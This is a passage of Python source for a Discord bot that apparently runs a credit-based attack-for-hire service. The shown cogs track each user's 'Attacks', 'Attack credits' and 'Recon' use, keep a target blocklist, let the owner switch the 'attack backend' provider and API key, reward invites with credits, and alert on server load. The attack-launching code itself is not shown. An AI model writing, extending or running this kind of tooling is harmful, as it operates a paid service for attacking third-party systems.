        self.bot.db.setbal(member.id, s)
        self.bot.db.audit(i.user.id, "credits.reset", str(member.id))
        await i.response.send_message(embed=e_ok("Reset", f"{member.mention} → **{s}**"))

    @app_commands.command(name="userinfo", description="Usage breakdown")
    @admin_only()
    async def userinfo(self, i, member: discord.Member):
        self.bot.economy.ensure(member.id)
        r = self.bot.db.user(member.id)
        a = self.bot.db.atk_totals(member.id)
        c = self.bot.db.recon_totals(member.id)
        e = emb(f"Account — {member}")
        e.add_field(name="Credits", value=r["credits"])
        e.add_field(name="Earned", value=r["earned"])
        e.add_field(name="Spent", value=r["spent"])
        e.add_field(name="Invites", value=r["invites"])
        e.add_field(name="Attacks", value=a["t"])
        e.add_field(name="Attack credits", value=a["s"])
        e.add_field(name="Recon", value=c["t"])
        e.add_field(name="Recon credits", value=c["s"])
        e.add_field(name="Banned", value="yes" if r["banned"] else "no")
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="audit", description="Recent admin events")
    @admin_only()
    async def audit(self, i):
        rows = self.bot.db.audits(20)
        if not rows:
            await i.response.send_message(embed=e_info("Empty"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Audit", "\n".join(
            f"<t:{r['created_at']}:t> `{r['action']}` <@{r['actor_id']}> {r['detail']}"
            for r in rows)), ephemeral=True)

    bl = app_commands.Group(name="blacklist", description="Blocked targets")

    @bl.command(name="add", description="Block a target")
    @admin_only()
    async def bl_add(self, i, target: str):
        try:
            h, _ = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)))
            return
        self.bot.db.bl_add(h, i.user.id)
        self.bot.db.audit(i.user.id, "blacklist.add", h)
        await i.response.send_message(embed=e_ok("Blocked", f"`{h}`"))

    @bl.command(name="remove", description="Unblock")
    @admin_only()
    async def bl_del(self, i, target: str):
        self.bot.db.bl_del(target.lower().strip())
        await i.response.send_message(embed=e_ok("Unblocked", target))

    @bl.command(name="list", description="Show blocklist")
    @admin_only()
    async def bl_list(self, i):
        rows = self.bot.db.bl_all()
        await i.response.send_message(embed=emb("Blacklist",
            "\n".join(f"`{r['target']}`" for r in rows) or "empty"), ephemeral=True)


class Owner(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    g = app_commands.Group(name="owner", description="Owner controls")

    @g.command(name="maintenance", description="Freeze or unfreeze everything")
    @owner_only()
    @app_commands.choices(state=[app_commands.Choice(name="on", value="on"),
                                 app_commands.Choice(name="off", value="off")])
    async def maint(self, i, state: app_commands.Choice[str], reason: str = ""):
        on = state.value == "on"
        self.cfg.set("maintenance", value=on)
        self.cfg.set("maintenance_reason", value=reason if on else "")
        self.cfg.save()
        if on:
            for t in list(self.bot.tasks_map.values()):
                t.cancel()
            self.bot.tasks_map.clear()
        await i.response.send_message(embed=(e_warn if on else e_ok)(
            "Maintenance " + state.value.upper(), reason or ""))

    @g.command(name="emergency", description="Instant freeze")
    @owner_only()
    async def emergency(self, i):
        self.cfg.set("maintenance", value=True)
        self.cfg.set("maintenance_reason", value="Emergency shutdown")
        self.cfg.save()
        for t in list(self.bot.tasks_map.values()):
            t.cancel()
        self.bot.tasks_map.clear()
        await i.response.send_message(embed=e_err("EMERGENCY OFF", "`/owner maintenance off` to resume"))

    @g.command(name="provider", description="Change attack backend")
    @owner_only()
    @app_commands.choices(name=[app_commands.Choice(name="cybermoon", value="cybermoon"),
                                app_commands.Choice(name="custom", value="custom"),
                                app_commands.Choice(name="simulate", value="simulate")])
    async def provider(self, i, name: app_commands.Choice[str] | None = None,
                       api_key: str | None = None, url_template: str | None = None):
        ch = []
        if name:
            self.cfg.set("provider", value=name.value); ch.append(name.value)
        if api_key is not None:
            self.cfg.set("provider_api_key", value=api_key); ch.append("key updated")
        if url_template is not None:
            self.cfg.set("custom_api_url", value=url_template); ch.append("template updated")
        if ch:
            self.cfg.save()
        await i.response.send_message(embed=emb("Provider",
            f"current `{self.cfg.get('provider')}` · key {'set' if self.cfg.get('provider_api_key') else 'unset'}"
            + ("\nchanged: " + ", ".join(ch) if ch else "")), ephemeral=True)

    @g.command(name="reload", description="Reload config and cogs")
    @owner_only()
    async def reload(self, i):
        await i.response.defer(ephemeral=True)
        self.cfg.load()
        fails = []
        for name in COGS:
            cog = self.bot.get_cog(name)
            if cog:
                try:
                    await self.bot.reload_extension("__main__") if False else await self.bot.remove_cog(name)
                    await self.bot.add_cog(globals()[name](self.bot))
                except Exception as exc:
                    fails.append(f"{name}: {exc}")
        await i.followup.send(embed=e_ok("Reloaded", "\n".join(fails) or "ok"), ephemeral=True)

    @g.command(name="setrole", description="Set access / admin roles")
    @owner_only()
    async def setrole(self, i, access_role: discord.Role | None = None,
                      admin_role: discord.Role | None = None):
        if access_role:
            self.cfg.set("access_role_ids", value=[access_role.id])
        if admin_role:
            self.cfg.set("admin_role_ids", value=[admin_role.id])
        self.cfg.save()
        await i.response.send_message(embed=e_ok("Roles updated",
            f"access `{access_role.id if access_role else 'unchanged'}` · "
            f"admin `{admin_role.id if admin_role else 'unchanged'}`"), ephemeral=True)


class Monitor(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.last = 0.0
        self.tick.start()

    def cog_unload(self):
        self.tick.cancel()

    @tasks.loop(seconds=20)
    async def tick(self):
        mon = self.cfg.get("monitor", default={}) or {}
        if not mon.get("enabled", True):
            return
        cpu, ram = psutil.cpu_percent(interval=None), psutil.virtual_memory().percent
        if cpu < int(mon.get("cpu_threshold", 85)) and ram < int(mon.get("ram_threshold", 85)):
            return
        if time.time() - self.last < int(mon.get("cooldown", 900)):
            return
        self.last = time.time()
        body = (f"CPU `{cpu:.1f}%` · RAM `{ram:.1f}%` · disk `{psutil.disk_usage('/').percent:.1f}%`\n"
                f"`/owner emergency` to freeze")
        for oid in self.cfg.owner_ids:
            try:
                u = self.bot.get_user(oid) or await self.bot.fetch_user(oid)
                await u.send(embed=e_warn("VPS under load", body))
            except Exception:
                pass

    @tick.before_loop
    async def before(self):
        await self.bot.wait_until_ready()
        psutil.cpu_percent(interval=None)


class Invites(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg, self.cache = bot, bot.cfg, {}

    async def prime(self, g):
        try:
            self.cache[g.id] = {x.code: (x.uses or 0) for x in await g.invites()}
        except Exception:
            pass

    @commands.Cog.listener()
    async def on_ready(self):
        for g in self.bot.guilds:
            await self.prime(g)

    @commands.Cog.listener()
    async def on_guild_join(self, g):
        await self.prime(g)

    @commands.Cog.listener()
    async def on_member_join(self, m):
        if m.bot:
            return
        self.bot.economy.ensure(m.id)
        before = self.cache.get(m.guild.id, {})
        try:
            invs = await m.guild.invites()
        except Exception:
            invs = []
        who = None
        for inv in invs:
            old = before.get(inv.code)
            if old is not None and (inv.uses or 0) > old:
                who = inv.inviter
                break
        self.cache[m.guild.id] = {x.code: (x.uses or 0) for x in invs}
        if not who or who.bot or who.id == m.id:
            return
        r = int(self.cfg.get("economy", "invite_reward", default=10))
        self.bot.db.invite(who.id)
        self.bot.economy.grant(who.id, r)
        self.bot.db.audit(who.id, "invite.reward", f"{m.id} +{r}")
        ch = self.bot.get_channel(self.cfg.get("log_channel_id", default=0) or 0)
        if ch:
            try:
                await ch.send(embed=e_info("Invite", f"**{who}** → **{m}** +{r}"))
            except Exception:
                pass


# ---------------------------------------------------------------- entry
def main():
    bot = Wacker()
    if not bot.cfg.token or bot.cfg.token == "PASTE_TOKEN":
        raise SystemExit("no token in config.json")
    try:
        bot.run(bot.cfg.token, log_handler=None)
    except discord.LoginFailure:
        raise SystemExit("invalid token")


if __name__ == "__main__":
    main()